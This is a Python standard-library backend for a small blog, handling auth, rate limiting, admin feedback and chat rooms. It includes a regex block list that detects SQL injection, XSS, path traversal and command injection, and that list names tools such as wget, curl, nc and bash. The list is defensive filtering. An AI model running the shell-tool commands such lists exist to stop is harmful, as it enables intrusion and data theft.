#!/usr/bin/env python3
"""极简博客后端认证服务（零第三方依赖，Python 标准库 + SQLite）。
监听 127.0.0.1:3000，配合 Nginx /api/ 反向代理使用。
"""

import base64
import hashlib
import hmac
import ipaddress
import json
import os
import re
import secrets
import sqlite3
import threading
import time
from http import cookies
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, quote as urlquote, unquote, urlparse

HOST = "127.0.0.1"
PORT = int(os.environ.get("AUTH_PORT", "3000"))
DB_PATH = os.environ.get("AUTH_DB", os.path.join(os.path.dirname(__file__), "auth.db"))
SESSION_TTL = 7 * 24 * 3600  # 7 天
COOKIE_NAME = "lab_session"

# ===== 注册限制（防止同一人批量注册多个账号）=====
# 同一 IP 在窗口期内最多注册数（默认 24 小时内 1 个）
REG_MAX_PER_IP = int(os.environ.get("AUTH_REG_MAX_PER_IP", "1"))
# 同一 IP 累计最多注册数（0 = 不限；默认 2 个）
REG_MAX_TOTAL_PER_IP = int(os.environ.get("AUTH_REG_MAX_TOTAL_PER_IP", "2"))
# 窗口时长（小时，默认 24）
REG_WINDOW_HOURS = int(os.environ.get("AUTH_REG_WINDOW_HOURS", "24"))
# 同一 IP 每小时最多提交注册请求次数（防止脚本狂刷）
REG_MAX_ATTEMPTS = int(os.environ.get("AUTH_REG_MAX_ATTEMPTS", "10"))
# 全站 24 小时最多注册数（0 = 不限；默认 30）
REG_DAILY_LIMIT = int(os.environ.get("AUTH_REG_DAILY_LIMIT", "30"))

# 写库加锁，避免多线程并发时绕过"先查后插"的限制
DB_LOCK = threading.Lock()

# ===== 在线聊天室（/api/chat/*）参数 =====
CHAT_CODE_RE = re.compile(r"^[A-Z0-9]{4,12}$")          # 房间码：4-12 位大写字母 / 数字
CHAT_MAX_TEXT = 2000                                     # 单条消息最长字数
CHAT_MAX_NAME = 30                                       # 群名最长字数
CHAT_MAX_AVATAR_EMOJI = 16                               # 文本头像（emoji）最大长度
CHAT_MAX_AVATAR_IMAGE = 40000                            # 图片头像 data URL 最大长度
CHAT_ONLINE_SECONDS = 20                                 # 多久没心跳算离线
CHAT_BODY_MAX = 1200000                                  # chat 接口请求体上限（上传分片 / 图片头像）
CHAT_MAX_ANNOUNCEMENT = 500                              # 群公告最长字数
CHAT_MAX_UPLOAD = 10 * 1024 * 1024                       # 单个图片 / 文件上限 10MB
CHAT_MAX_CHUNK = 512 * 1024                              # 单个上传分片上限（原始字节）
CHAT_REACTION_EMOJIS = {"👍", "❤️", "😂", "😮", "😢", "🔥", "🎉", "👏", "🤔", "👀"}
AVATAR_DATA_RE = re.compile(r"^data:image/(png|jpeg|webp);base64,[A-Za-z0-9+/=]+$")
# 聊天附件存放目录（与 auth.db 同目录下的 chat_uploads/，可用 CHAT_UPLOAD_DIR 覆盖）
UPLOAD_DIR = os.environ.get("CHAT_UPLOAD_DIR", os.path.join(os.path.dirname(DB_PATH), "chat_uploads"))
UPLOAD_LOCK = threading.Lock()
UPLOAD_SESSIONS = {}  # uploadId -> 上传中的会话（分片暂存内存，finish 时落盘）

# ===== 用户反馈 / 改进建议（/api/feedback）参数 =====
FEEDBACK_BODY_MAX = 16384                                # 请求体上限
FEEDBACK_MIN_CONTENT = 5                                 # 反馈内容最少字数
FEEDBACK_MAX_CONTENT = 2000                              # 反馈内容最多字数
FEEDBACK_MAX_CONTACT = 100                               # 联系方式最多字数
FEEDBACK_MAX_PAGE = 120                                  # 来源页面最多字数
FEEDBACK_CATEGORIES = ("建议", "问题反馈", "新功能", "其他")
FEEDBACK_COOLDOWN_SECONDS = 20                           # 同一 IP 两次提交最短间隔
FEEDBACK_MAX_PER_HOUR = 10                               # 同一 IP 每小时最多提交条数
FEEDBACK_STATUSES = ("new", "read", "done")              # 待处理 / 已读 / 已处理
ADMIN_FEEDBACK_PAGE = 30                                 # 管理页每页条数
ADMIN_FEEDBACK_PAGE_MAX = 100

# ===== 管理员账号（可访问 /api/admin/* 与 #/admin 页面）=====
# 可用环境变量 AUTH_ADMIN_USERS 指定（逗号分隔用户名，如 "alice,bob"）；
# 未设置时默认把最早注册的账号（users.id 最小）当作管理员（站长自己的号）。
ADMIN_USERS = {u.strip() for u in os.environ.get("AUTH_ADMIN_USERS", "").split(",") if u.strip()}

# ===== 极客大脑排行榜（/api/leaderboard/brain-lab）参数 =====
LEADERBOARD_TOP_N = 10                # GET 返回前 N 名
LEADERBOARD_SCORE_MIN = 80            # 反应成绩下限（毫秒），防 0 / 负数乱填
LEADERBOARD_SCORE_MAX = 5000          # 反应成绩上限（毫秒）
LEADERBOARD_COOLDOWN_SECONDS = 60     # 同一 IP 两次提交最短间隔
LEADERBOARD_MAX_PER_HOUR = 30         # 同一 IP 每小时最多提交次数
LEADERBOARD_GUEST_NAME_MAX = 12       # 游客名最大长度（前端拼接后校验）

# 注册用户名白名单：中英文、数字、下划线、点、短横线、间隔号（防止奇怪字符进入账号体系）
USERNAME_RE = re.compile(r"^[A-Za-z0-9_\-一-龥.·]{2,24}$")


# ===== 全站输入安全检测（防 SQL 注入 / XSS / 路径穿越 / 命令注入）=====
class UnsafeInputError(ValueError):
    """输入命中危险特征时抛出，由 do_GET / do_POST 统一转成 400 响应。"""


SECURITY_RULES = [
    ("SQL 注入", [
        re.compile(r"(?i)\bunion\s+(?:all\s+|distinct\s+)?select\b"),
        re.compile(r"(?i)\b(?:drop|truncate|alter)\s+(?:table|database|schema)\b"),
        re.compile(r"(?i)\b(?:insert\s+into|delete\s+from|update\s+\w+\s+set)\b"),
        re.compile(r"(?i)\bselect\b[\s\S]{0,80}?\bfrom\b"),
        re.compile(r"(?i)\binformation_schema\b|\bxp_cmdshell\b|\binto\s+(?:out|dump)file\b"),
        re.compile(r"(?i)\b(?:sleep|benchmark|pg_sleep|waitfor\s+delay)\s*\("),
        re.compile(r"(?i);\s*(?:select|insert|update|delete|drop|alter|create|truncate|attach|pragma|exec(?:ute)?)\b"),
        re.compile(r"(?i)(?:'|%27|\))\s*(?:or|and)\s+['\"]?\w+['\"]?\s*=\s*['\"]?\w+"),
        re.compile(r"(?i)(?:'|%27|\))\s*(?:or|and)\s+\d+\s*(?:--|#|/\*)"),
        re.compile(r"(?i)(?:'|%27)\s*(?:--|#|/\*)"),
    ]),
    ("XSS 脚本注入", [
        re.compile(r"(?i)<\s*/?\s*script\b"),
        re.compile(r"(?i)javascript\s*:"),
        re.compile(r"(?i)\bdata\s*:\s*text/html"),
        re.compile(r"(?i)\bon(?:error|load|click|mouseover|mouseenter|focus|blur|input|submit|change|toggle|animationstart|pointerover)\s*="),
        re.compile(r"(?i)<\s*(?:iframe|object|embed|base|meta)\b"),
        re.compile(r"(?i)expression\s*\("),
    ]),
    ("路径穿越", [
        re.compile(r"(?i)(?:\.\.[/\\]|%2e%2e(?:%2f|%5c|/|\\)|\.\.%2f|\.\.%5c)"),
    ]),
    ("命令注入", [
        re.compile(r"(?i)(?:;|\||&&|\$\()\s*(?:cat|ls|rm|wget|curl|nc|bash|sh|powershell|chmod|whoami|uname|id)\b"),
        re.compile(r"(?i)(?:\$\(|`)[^`\n]*(?:cat|ls|rm|wget|curl|bash|sh)[^`\n]*(?:\)|`)"),
    ]),
]

# 请求体字段名 → 中文提示名（让报错更容易看懂）
FIELD_LABELS = {
    "username": "用户名", "password": "密码", "text": "文本内容", "name": "名称",
    "content": "反馈内容", "contact": "联系方式", "page": "页面地址", "category": "分类",
    "target": "目标成员", "action": "操作", "q": "搜索关键词", "code": "房间码",
    "avatar": "头像", "mime": "文件类型", "data": "数据", "mentions": "提及列表",
}


def detect_unsafe_input(value) -> str:
    """检测字符串是否包含危险输入特征；命中返回威胁名称，否则空串。
    同时检查原文与 URL 解码一次后的文本，防止 %27 / %3Cscript 之类编码绕过。"""
    if not isinstance(value, str) or not value:
        return ""
    probe = value
    if "%" in value:
        try:
            probe = value + "\n" + unquote(value)
        except Exception:
            probe = value
    for label, patterns in SECURITY_RULES:
        for pat in patterns:
            if pat.search(probe):
                return label
    return ""


def check_input_safe(value, field="输入") -> None:
    """命中危险特征直接抛出 UnsafeInputError（带中文提示）。"""
    threat = detect_unsafe_input(value)
    if threat:
        raise UnsafeInputError(f"{field}包含疑似 {threat} 的内容，请修改后重试")


def check_control_chars(value, field="输入", allow_newline=False) -> None:
    """拒绝 NUL 与其他控制字符（多行文本允许 \\n \\r \\t）。"""
    for ch in value:
        o = ord(ch)
        if o == 0 or (o < 32 and not (allow_newline and ch in "\n\r\t")):
            raise UnsafeInputError(f"{field}包含非法控制字符")


def scan_json_inputs(obj, field="输入") -> None:
    """递归扫描 JSON 请求体里的所有字符串值。"""
    if isinstance(obj, str):
        check_input_safe(obj, field)
        check_control_chars(obj, field, allow_newline=True)
    elif isinstance(obj, dict):
        for k, v in obj.items():
            key = str(k)
            scan_json_inputs(v, FIELD_LABELS.get(key, key[:24] or field))
    elif isinstance(obj, list):
        for v in obj:
            scan_json_inputs(v, field)


# 反馈提交频率限制（内存记录，服务重启后重置）
_feedback_lock = threading.Lock()
_feedback_log = {}  # ip -> [时间戳]


def feedback_attempt_allowed(ip: str):
    """检查反馈提交频率。返回 (是否允许, 错误提示)。"""
    now = time.time()
    with _feedback_lock:
        arr = [t for t in _feedback_log.get(ip, []) if now - t < 3600]
        if arr and now - arr[-1] < FEEDBACK_COOLDOWN_SECONDS:
            wait = int(FEEDBACK_COOLDOWN_SECONDS - (now - arr[-1])) + 1
            return False, f"提交太频繁，请 {wait} 秒后再试"
        if len(arr) >= FEEDBACK_MAX_PER_HOUR:
            return False, "提交过于频繁，请稍后再试"
        arr.append(now)
        _feedback_log[ip] = arr
        if len(_feedback_log) > 10000:
            for k in [k for k, v in _feedback_log.items() if not v or now - v[-1] > 3600]:
                del _feedback_log[k]
        return True, ""


# 排行榜提交频率限制（内存记录，服务重启后重置）
_leaderboard_lock = threading.Lock()
_leaderboard_log = {}  # ip -> [时间戳]


def leaderboard_attempt_allowed(ip: str, now: int):
    """检查排行榜提交频率。返回 (是否允许, 错误提示)。"""
    with _leaderboard_lock:
        arr = [t for t in _leaderboard_log.get(ip, []) if now - t < 3600]
        if arr and now - arr[-1] < LEADERBOARD_COOLDOWN_SECONDS:
            wait = int(LEADERBOARD_COOLDOWN_SECONDS - (now - arr[-1])) + 1
            return False, f"提交太频繁，请 {wait} 秒后再试"
        if len(arr) >= LEADERBOARD_MAX_PER_HOUR:
            return False, "提交过于频繁，请稍后再试"
        arr.append(now)
        _leaderboard_log[ip] = arr
        if len(_leaderboard_log) > 10000:
            for k in [k for k, v in _leaderboard_log.items() if not v or now - v[-1] > 3600]:
                del _leaderboard_log[k]
        return True, ""


# 登录失败限频（防在线暴力破解；内存记录，服务重启后重置）
# 三个维度：同一 IP / 同一 IP+用户名 / 同一用户名（跨 IP，阈值放宽，避免被恶意锁号）
LOGIN_WINDOW_SECONDS = 15 * 60          # 失败次数的统计窗口
LOGIN_MAX_FAILS_PER_IP = 20             # 同一 IP 窗口内最多失败次数
LOGIN_MAX_FAILS_PER_PAIR = 5            # 同一 IP + 同一用户名最多失败次数
LOGIN_MAX_FAILS_PER_USER = 30           # 同一用户名（跨 IP）最多失败次数
_login_lock = threading.Lock()
_login_fails = {}  # ("ip"|"pair"|"user", ...) -> [时间戳]


def _login_keys(ip: str, username: str):
    return (("ip", ip), ("pair", ip, username), ("user", username))


def login_attempt_allowed(ip: str, username: str, now: int):
    """检查登录是否被暂时禁止。返回 (是否允许, 需等待秒数)。"""
    limits = (LOGIN_MAX_FAILS_PER_IP, LOGIN_MAX_FAILS_PER_PAIR, LOGIN_MAX_FAILS_PER_USER)
    wait = 0
    with _login_lock:
        for key, limit in zip(_login_keys(ip, username), limits):
            arr = [t for t in _login_fails.get(key, []) if now - t < LOGIN_WINDOW_SECONDS]
            if arr:
                _login_fails[key] = arr
            else:
                _login_fails.pop(key, None)
            if len(arr) >= limit:
                wait = max(wait, int(LOGIN_WINDOW_SECONDS - (now - arr[0])) + 1)
        if len(_login_fails) > 20000:
            for k in [k for k, v in _login_fails.items() if not v or now - v[-1] > LOGIN_WINDOW_SECONDS]:
                del _login_fails[k]
    return (wait == 0), wait


def login_record_fail(ip: str, username: str, now: int):
    """记录一次登录失败。"""
    with _login_lock:
        for key in _login_keys(ip, username):
            arr = _login_fails.setdefault(key, [])
            arr.append(now)
            # 单键记录上限，避免被刷爆内存（限频判定只需要最近若干条）
            if len(arr) > 200:
                del arr[:-100]


def login_record_success(ip: str, username: str):
    """登录成功：清掉该 IP+用户名 与 用户名的失败记录；IP 维度保留（防止用正确账号清洗 IP 计数）"""
    with _login_lock:
        _login_fails.pop(("pair", ip, username), None)
        _login_fails.pop(("user", username), None)


def like_escape(s: str) -> str:
    """转义 SQL LIKE 通配符（配合 ESCAPE '\\' 使用）"""
    return s.replace("\\", "\\\\").replace("%", "\\%").replace("_", "\\_")


def normalize_avatar(value):
    """校验 / 规整头像字段。返回 (是否合法, 规整后的值)：
    · 空字符串 → 清空头像（前端回退为首字母头像）
    · data:image/(png|jpeg|webp);base64,... 且长度受限 → 图片头像
    · 其他短文本（emoji 等，≤16 字符）→ 文本头像"""
    if not isinstance(value, str):
        return False, ""
    v = value.strip()
    if v == "":
        return True, ""
    if v.startswith("data:"):
        if len(v) > CHAT_MAX_AVATAR_IMAGE or not AVATAR_DATA_RE.match(v):
            return False, ""
        return True, v
    if len(v) > CHAT_MAX_AVATAR_EMOJI:
        return False, ""
    # 不允许换行 / 控制字符
    if any(ord(ch) < 32 for ch in v):
        return False, ""
    return True, v


def normalize_room_code(value) -> str:
    """房间码规整：去空白并转大写（不合法返回空串）"""
    code = re.sub(r"\s+", "", str(value or "")).upper()
    return code if CHAT_CODE_RE.match(code) else ""

# 注册尝试频率限制（内存记录，服务重启后重置）
_attempt_lock = threading.Lock()
_attempt_log = {}  # ip -> [时间戳]


def register_attempt_allowed(ip: str) -> bool:
    """检查并记录一次注册尝试：同一 IP 每小时超过 REG_MAX_ATTEMPTS 次则拒绝。"""
    now = time.time()
    with _attempt_lock:
        arr = [t for t in _attempt_log.get(ip, []) if now - t < 3600]
        if len(arr) >= REG_MAX_ATTEMPTS:
            _attempt_log[ip] = arr
            return False
        arr.append(now)
        _attempt_log[ip] = arr
        # 清理过期记录，防止内存无限增长
        if len(_attempt_log) > 10000:
            for k in [k for k, v in _attempt_log.items() if not v or now - v[-1] > 3600]:
                del _attempt_log[k]
        return True


def init_db():
    with sqlite3.connect(DB_PATH) as conn:
        conn.execute(
            """
            CREATE TABLE IF NOT EXISTS users (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                username TEXT UNIQUE NOT NULL,
                password_hash TEXT NOT NULL,
                created_at INTEGER NOT NULL,
                ip TEXT NOT NULL DEFAULT ''
            )
            """
        )
        # 旧库迁移：补上 ip 列（记录注册来源 IP，用于注册数量限制）
        cols = [r[1] for r in conn.execute("PRAGMA table_info(users)").fetchall()]
        if "ip" not in cols:
            conn.execute("ALTER TABLE users ADD COLUMN ip TEXT NOT NULL DEFAULT ''")
        # 旧库迁移：补上头像列（聊天室用；emoji 短文本或 data URL）
        if "avatar" not in cols:
            conn.execute("ALTER TABLE users ADD COLUMN avatar TEXT NOT NULL DEFAULT ''")
        conn.execute(
            """
            CREATE TABLE IF NOT EXISTS sessions (
                token TEXT PRIMARY KEY,
                username TEXT NOT NULL,
                expires_at INTEGER NOT NULL
            )
            """
        )
        # ===== 在线聊天室数据表 =====
        conn.execute(
            """
            CREATE TABLE IF NOT EXISTS chat_rooms (
                code TEXT PRIMARY KEY,
                name TEXT NOT NULL,
                avatar TEXT NOT NULL DEFAULT '💬',
                owner TEXT NOT NULL,
                created_at INTEGER NOT NULL
            )
            """
        )
        conn.execute(
            """
            CREATE TABLE IF NOT EXISTS chat_members (
                code TEXT NOT NULL,
                username TEXT NOT NULL,
                joined_at INTEGER NOT NULL,
                last_seen INTEGER NOT NULL DEFAULT 0,
                PRIMARY KEY (code, username)
            )
            """
        )
        conn.execute(
            """
            CREATE TABLE IF NOT EXISTS chat_messages (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                code TEXT NOT NULL,
                username TEXT NOT NULL,
                text TEXT NOT NULL,
                kind TEXT NOT NULL DEFAULT 'text',
                created_at INTEGER NOT NULL
            )
            """
        )
        # 旧库迁移：补齐聊天室新功能字段（公告 / 置顶 / 管理员 / 禁言 / 已读 / 回复 / 撤回 / 附件 / @提及）
        def ensure_cols(table, defs):
            have = [r[1] for r in conn.execute(f"PRAGMA table_info({table})").fetchall()]
            for col, ddl in defs:
                if col not in have:
                    conn.execute(f"ALTER TABLE {table} ADD COLUMN {col} {ddl}")

        ensure_cols("chat_rooms", [
            ("announcement", "TEXT NOT NULL DEFAULT ''"),
            ("announcement_by", "TEXT NOT NULL DEFAULT ''"),
            ("announcement_at", "INTEGER NOT NULL DEFAULT 0"),
            ("pin_id", "INTEGER NOT NULL DEFAULT 0"),
        ])
        ensure_cols("chat_members", [
            ("is_admin", "INTEGER NOT NULL DEFAULT 0"),
            ("muted_until", "INTEGER NOT NULL DEFAULT 0"),
            ("last_read_id", "INTEGER NOT NULL DEFAULT 0"),
        ])
        ensure_cols("chat_messages", [
            ("reply_to", "INTEGER NOT NULL DEFAULT 0"),
            ("deleted", "INTEGER NOT NULL DEFAULT 0"),
            ("updated_at", "INTEGER NOT NULL DEFAULT 0"),
            ("file_id", "INTEGER NOT NULL DEFAULT 0"),
            ("mentions", "TEXT NOT NULL DEFAULT ''"),
        ])
        # 旧消息补上 updated_at，避免增量更新查询漏掉
        conn.execute("UPDATE chat_messages SET updated_at = created_at WHERE updated_at = 0")
        conn.execute(
            """
            CREATE TABLE IF NOT EXISTS chat_files (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                code TEXT NOT NULL,
                username TEXT NOT NULL,
                name TEXT NOT NULL,
                mime TEXT NOT NULL,
                size INTEGER NOT NULL,
                stored TEXT NOT NULL,
                created_at INTEGER NOT NULL
            )
            """
        )
        conn.execute(
            """
            CREATE TABLE IF NOT EXISTS chat_reactions (
                message_id INTEGER NOT NULL,
                username TEXT NOT NULL,
                emoji TEXT NOT NULL,
                created_at INTEGER NOT NULL,
                PRIMARY KEY (message_id, username, emoji)
            )
            """
        )
        conn.execute(
            "CREATE INDEX IF NOT EXISTS idx_chat_messages_code_id ON chat_messages (code, id)"
        )
        conn.execute(
            "CREATE INDEX IF NOT EXISTS idx_chat_reactions_msg ON chat_reactions (message_id)"
        )
        # ===== 用户反馈 / 改进建议 =====
        conn.execute(
            """
            CREATE TABLE IF NOT EXISTS feedback (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                username TEXT NOT NULL DEFAULT '',
                category TEXT NOT NULL DEFAULT '建议',
                content TEXT NOT NULL,
                contact TEXT NOT NULL DEFAULT '',
                page TEXT NOT NULL DEFAULT '',
                ip TEXT NOT NULL DEFAULT '',
                status TEXT NOT NULL DEFAULT 'new',
                created_at INTEGER NOT NULL
            )
            """
        )
        # 旧库迁移：补上反馈处理状态 / 处理时间字段
        ensure_cols("feedback", [
            ("status", "TEXT NOT NULL DEFAULT 'new'"),
            ("handled_at", "INTEGER NOT NULL DEFAULT 0"),
        ])
        conn.execute("CREATE INDEX IF NOT EXISTS idx_feedback_created ON feedback (created_at)")
        # ===== 极客大脑（brain-lab）全站排行榜 =====
        conn.execute(
            """
            CREATE TABLE IF NOT EXISTS leaderboard (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                username TEXT NOT NULL DEFAULT '',
                guest_name TEXT NOT NULL DEFAULT '',
                score INTEGER NOT NULL,
                ip TEXT NOT NULL DEFAULT '',
                created_at INTEGER NOT NULL
            )
            """
        )
        conn.execute("CREATE INDEX IF NOT EXISTS idx_leaderboard_score ON leaderboard (score, id)")
        conn.commit()


def hash_password(password: str) -> str:
    salt = secrets.token_hex(16)
    dk = hashlib.scrypt(password.encode("utf-8"), salt=salt.encode("utf-8"), n=16384, r=8, p=1)
    return f"{salt}${dk.hex()}"


def verify_password(password: str, stored: str) -> bool:
    try:
        salt, hex_dk = stored.split("$", 1)
    except ValueError:
        return False
    dk = hashlib.scrypt(password.encode("utf-8"), salt=salt.encode("utf-8"), n=16384, r=8, p=1)
    return hmac.compare_digest(dk.hex(), hex_dk)


class AuthHandler(BaseHTTPRequestHandler):
    def log_message(self, format, *args):
        # 精简日志输出
        pass

    def _send_json(self, status: int, payload: dict, extra_headers=None):
        body = json.dumps(payload, ensure_ascii=False).encode("utf-8")
        self.send_response(status)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        self.send_header("X-Content-Type-Options", "nosniff")
        # 全站 HTTPS：API 响应也带上 HSTS（静态页面的安全头在 Nginx 配置里加）
        self.send_header("Strict-Transport-Security", "max-age=31536000; includeSubDomains")
        if extra_headers:
            for k, v in extra_headers:
                self.send_header(k, v)
        self.end_headers()
        self.wfile.write(body)

    def _read_json(self, max_len=8192):
        try:
            length = int(self.headers.get("Content-Length", "0") or "0")
        except (TypeError, ValueError):
            return None
        if length <= 0 or length > max_len:
            return None
        try:
            data = json.loads(self.rfile.read(length).decode("utf-8"))
        except Exception:
            return None
        # 全站输入安全检测：请求体里的每个字符串都过一遍危险特征扫描
        scan_json_inputs(data)
        return data

    def _check_query_safe(self, parsed) -> None:
        """查询字符串安全检测：所有参数名与参数值都过一遍危险特征扫描。"""
        for key, vals in parse_qs(parsed.query).items():
            check_input_safe(key, "查询参数")
            for v in vals:
                check_input_safe(v, f"参数 {key[:24]}")

    def _client_ip(self) -> str:
        """获取客户端真实 IP。
        依赖 Nginx 反代覆盖 X-Real-IP（proxy_set_header X-Real-IP $remote_addr），
        这样客户端自带的同名请求头会被 Nginx 丢弃，无法伪造限频用的 IP。
        没有 X-Real-IP 时退回 X-Forwarded-For 的最后一个值（由代理追加、最靠近本机），
        而不是第一个值（第一个值客户端可随意伪造）。最后统一做 IP 格式校验。"""
        ip = (self.headers.get("X-Real-IP") or "").strip()
        if not ip:
            xff = self.headers.get("X-Forwarded-For", "")
            if xff:
                ip = xff.split(",")[-1].strip()
        if not ip:
            ip = self.client_address[0]
        try:
            ip = str(ipaddress.ip_address(ip))
        except ValueError:
            ip = self.client_address[0]
        return ip[:64]

    def _get_session_token(self) -> str:
        raw = self.headers.get("Cookie", "")
        if not raw:
            return ""
        c = cookies.SimpleCookie()
        c.load(raw)
        morsel = c.get(COOKIE_NAME)
        return morsel.value if morsel else ""

    def _set_session_cookie(self, token: str, max_age: int):
        return (
            "Set-Cookie",
            f"{COOKIE_NAME}={token}; Path=/; HttpOnly; Secure; SameSite=Lax; Max-Age={max_age}",
        )

    def _current_user(self) -> str:
        """根据会话 Cookie 取当前登录用户名；未登录 / 过期返回空串。"""
        token = self._get_session_token()
        if not token:
            return ""
        now = int(time.time())
        with sqlite3.connect(DB_PATH) as conn:
            row = conn.execute(
                "SELECT username, expires_at FROM sessions WHERE token = ?", (token,)
            ).fetchone()
            if not row or row[1] < now:
                if row:
                    conn.execute("DELETE FROM sessions WHERE token = ?", (token,))
                    conn.commit()
                return ""
            return row[0]

    # ========== 管理员：反馈管理（/api/admin/feedback） ==========
    def _is_admin(self, username: str, conn=None) -> bool:
        """判断是否为管理员。AUTH_ADMIN_USERS 未配置时默认最早注册的账号是管理员。"""
        if not username:
            return False
        if ADMIN_USERS:
            return username in ADMIN_USERS
        if conn is not None:
            row = conn.execute("SELECT username FROM users ORDER BY id ASC LIMIT 1").fetchone()
            return bool(row and row[0] == username)
        with sqlite3.connect(DB_PATH) as c2:
            row = c2.execute("SELECT username FROM users ORDER BY id ASC LIMIT 1").fetchone()
            return bool(row and row[0] == username)

    def _feedback_item_dict(self, row):
        return {
            "id": row[0], "username": row[1] or "", "category": row[2] or "建议",
            "content": row[3] or "", "contact": row[4] or "", "page": row[5] or "",
            "ip": row[6] or "", "status": row[7] or "new",
            "createdAt": row[8] or 0, "handledAt": row[9] or 0,
        }

    def _handle_feedback_admin_get(self, parsed):
        """管理页拉取反馈列表（GET /api/admin/feedback?status=&before=&limit=）"""
        username = self._current_user()
        if not username:
            return self._send_json(401, {"error": "请先登录"})
        if not self._is_admin(username):
            return self._send_json(403, {"error": "无权限：仅管理员可访问"})
        qs = parse_qs(parsed.query)
        status = (qs.get("status") or ["all"])[0].strip().lower()
        if status not in ("all",) + FEEDBACK_STATUSES:
            return self._send_json(400, {"error": "状态参数不正确"})
        try:
            before = int((qs.get("before") or ["0"])[0])
            limit = int((qs.get("limit") or [str(ADMIN_FEEDBACK_PAGE)])[0])
        except ValueError:
            return self._send_json(400, {"error": "参数错误"})
        before = max(0, before)
        limit = max(1, min(limit, ADMIN_FEEDBACK_PAGE_MAX))
        cols = "id, username, category, content, contact, page, ip, status, created_at, handled_at"
        where, args = [], []
        if status != "all":
            where.append("status = ?")
            args.append(status)
        if before > 0:
            where.append("id < ?")
            args.append(before)
        sql = "SELECT " + cols + " FROM feedback"
        if where:
            sql += " WHERE " + " AND ".join(where)
        sql += " ORDER BY id DESC LIMIT ?"
        args.append(limit + 1)  # 多取一条判断是否还有更多
        with sqlite3.connect(DB_PATH) as conn:
            rows = conn.execute(sql, tuple(args)).fetchall()
            has_more = len(rows) > limit
            rows = rows[:limit]
            counts = {"all": 0, "new": 0, "read": 0, "done": 0}
            for st, c in conn.execute("SELECT status, COUNT(*) FROM feedback GROUP BY status"):
                counts["all"] += c
                if st in counts:
                    counts[st] = c
        items = [self._feedback_item_dict(r) for r in rows]
        return self._send_json(200, {"ok": True, "items": items, "counts": counts, "hasMore": has_more})

    def _handle_feedback_admin_post(self):
        """管理页操作反馈（POST /api/admin/feedback）：修改状态 / 删除"""
        username = self._current_user()
        if not username:
            return self._send_json(401, {"error": "请先登录"})
        if not self._is_admin(username):
            return self._send_json(403, {"error": "无权限：仅管理员可访问"})
        data = self._read_json(max_len=8192)
        if not isinstance(data, dict):
            return self._send_json(400, {"error": "请求格式错误"})
        try:
            fid = int(data.get("id") or 0)
        except (TypeError, ValueError):
            fid = 0
        if fid <= 0:
            return self._send_json(400, {"error": "参数错误"})
        action = str(data.get("action", "") or "")
        now = int(time.time())
        with DB_LOCK, sqlite3.connect(DB_PATH) as conn:
            row = conn.execute("SELECT id FROM feedback WHERE id = ?", (fid,)).fetchone()
            if not row:
                return self._send_json(404, {"error": "反馈不存在或已删除"})
            if action == "status":
                status = str(data.get("status", "") or "").strip().lower()
                if status not in FEEDBACK_STATUSES:
                    return self._send_json(400, {"error": "状态参数不正确"})
                handled_at = now if status in ("read", "done") else 0
                conn.execute(
                    "UPDATE feedback SET status = ?, handled_at = ? WHERE id = ?",
                    (status, handled_at, fid),
                )
                conn.commit()
            elif action == "delete":
                conn.execute("DELETE FROM feedback WHERE id = ?", (fid,))
                conn.commit()
                return self._send_json(200, {"ok": True, "deleted": fid})
            else:
                return self._send_json(400, {"error": "未知操作"})
            row = conn.execute(
                "SELECT id, username, category, content, contact, page, ip, status, created_at, handled_at FROM feedback WHERE id = ?",
                (fid,),
            ).fetchone()
            item = self._feedback_item_dict(row)
        return self._send_json(200, {"ok": True, "item": item})

    # ========== 在线聊天室（/api/chat/*） ==========
    def _chat_member(self, conn, code: str, username: str):
        """取成员信息（含角色 / 禁言 / 已读位置）；不是成员返回 None。"""
        row = conn.execute(
            """SELECT m.username, m.joined_at, m.last_seen, m.is_admin, m.muted_until,
                      m.last_read_id, r.owner
               FROM chat_members m JOIN chat_rooms r ON r.code = m.code
               WHERE m.code = ? AND m.username = ?""",
            (code, username),
        ).fetchone()
        if not row:
            return None
        return {
            "username": row[0], "joinedAt": row[1], "lastSeen": row[2],
            "isAdmin": bool(row[3]), "mutedUntil": row[4] or 0,
            "lastRead": row[5] or 0, "isOwner": row[0] == row[6], "owner": row[6],
        }

    def _chat_can_manage(self, conn, code: str, username: str) -> bool:
        m = self._chat_member(conn, code, username)
        return bool(m and (m["isOwner"] or m["isAdmin"]))

    def _chat_room_dict(self, conn, code: str):
        """读取房间信息（含成员数、公告、置顶消息 id）"""
        row = conn.execute(
            """SELECT code, name, avatar, owner, created_at, announcement,
                      announcement_by, announcement_at, pin_id
               FROM chat_rooms WHERE code = ?""",
            (code,),
        ).fetchone()
        if not row:
            return None
        cnt = conn.execute(
            "SELECT COUNT(*) FROM chat_members WHERE code = ?", (code,)
        ).fetchone()[0]
        return {
            "code": row[0], "name": row[1], "avatar": row[2], "owner": row[3],
            "createdAt": row[4], "announcement": row[5] or "",
            "announcementBy": row[6] or "", "announcementAt": row[7] or 0,
            "pinId": row[8] or 0, "memberCount": cnt,
        }

    def _chat_is_member(self, conn, code: str, username: str) -> bool:
        return conn.execute(
            "SELECT 1 FROM chat_members WHERE code = ? AND username = ?", (code, username)
        ).fetchone() is not None

    def _chat_system_msg(self, conn, code: str, actor: str, text: str, now: int):
        conn.execute(
            """INSERT INTO chat_messages (code, username, text, kind, created_at, updated_at)
               VALUES (?, ?, ?, 'system', ?, ?)""",
            (code, actor, text, now, now),
        )

    def _chat_members_payload(self, conn, code: str, owner: str, now: int):
        rows = conn.execute(
            """SELECT m.username, m.joined_at, m.last_seen, m.is_admin, m.muted_until,
                      m.last_read_id, COALESCE(u.avatar, '')
               FROM chat_members m LEFT JOIN users u ON u.username = m.username
               WHERE m.code = ? ORDER BY m.joined_at ASC, m.username ASC""",
            (code,),
        ).fetchall()
        out = []
        for r in rows:
            is_owner = r[0] == owner
            out.append({
                "username": r[0], "joinedAt": r[1],
                "online": (now - r[2]) <= CHAT_ONLINE_SECONDS,
                "isOwner": is_owner, "isAdmin": (bool(r[3]) and not is_owner),
                "mutedUntil": r[4] or 0, "lastRead": r[5] or 0,
                "avatar": r[6] or "",
            })
        return out

